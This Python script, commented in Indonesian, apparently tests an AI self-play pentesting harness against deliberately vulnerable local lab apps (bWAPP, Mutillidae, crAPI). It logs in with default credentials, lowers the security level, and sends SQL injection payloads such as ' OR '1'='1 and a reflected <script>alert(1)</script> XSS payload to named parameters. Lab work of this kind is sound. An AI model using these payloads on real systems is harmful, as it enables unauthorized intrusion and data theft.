# -*- coding: utf-8 -*-
# Probe bWAPP + Mutillidae + crAPI setelah setup DB. Cari endpoint yg flag harness-nya KENA.
import sys, json
sys.path.insert(0, "/home/ubuntu")
import agentic_selfplay_vllm as A

S = A.SESSION

# --- bWAPP: login bee/bug + set security low ---
def bwapp_login():
    try:
        S.get("http://localhost:8083/login.php", timeout=10)
        S.post("http://localhost:8083/login.php", data={"login":"bee","password":"bug","security_level":"0","form":"submit"}, timeout=10)
        return True
    except Exception as e:
        return str(e)[:80]

def tp(url, param, payload):
    try:
        r = A.tool_test_param({"url": url, "param": param, "payload": payload})
        d = json.loads(r) if isinstance(r,str) and r.strip().startswith("{") else {"raw":str(r)[:100]}
        return {"status": d.get("status"), "flags": {k:v for k,v in d.items() if v is True and k.endswith(("_confirmed","_signature","_blind"))}}
    except Exception as e:
        return {"err": str(e)[:90]}

print("=== bWAPP login:", bwapp_login())
print("## bWAPP SQLi (sqli_1.php title) ##")
print(" ' ->", tp("http://localhost:8083/sqli_1.php?title=x&action=search","title","'"))
print(" OR ->", tp("http://localhost:8083/sqli_1.php?title=x&action=search","title","' OR '1'='1"))
print("## bWAPP XSS (xss_get) ##")
print(" xss ->", tp("http://localhost:8083/xss_get.php?firstname=x&lastname=y&form=submit","firstname","<script>alert(1)</script>"))

print("## Mutillidae SQLi (user-info) ##")
print(" ' ->", tp("http://localhost:8084/index.php?page=user-info.php&username=x&password=y&user-info-php-submit-button=View","username","'"))
print("## Mutillidae XSS (dns-lookup reflect via page) ##")
print(" xss name ->", tp("http://localhost:8084/index.php?page=user-info.php&username=x","username","<script>alert(1)</script>"))

print("## crAPI signup (POST, cek via body) ##")
try:
    b = A.tool_get_body_summary({"url":"http://localhost:8888/identity/api/auth/signup"})
    print(" signup:", str(b)[:120])
except Exception as e:
    print(" err", str(e)[:80])
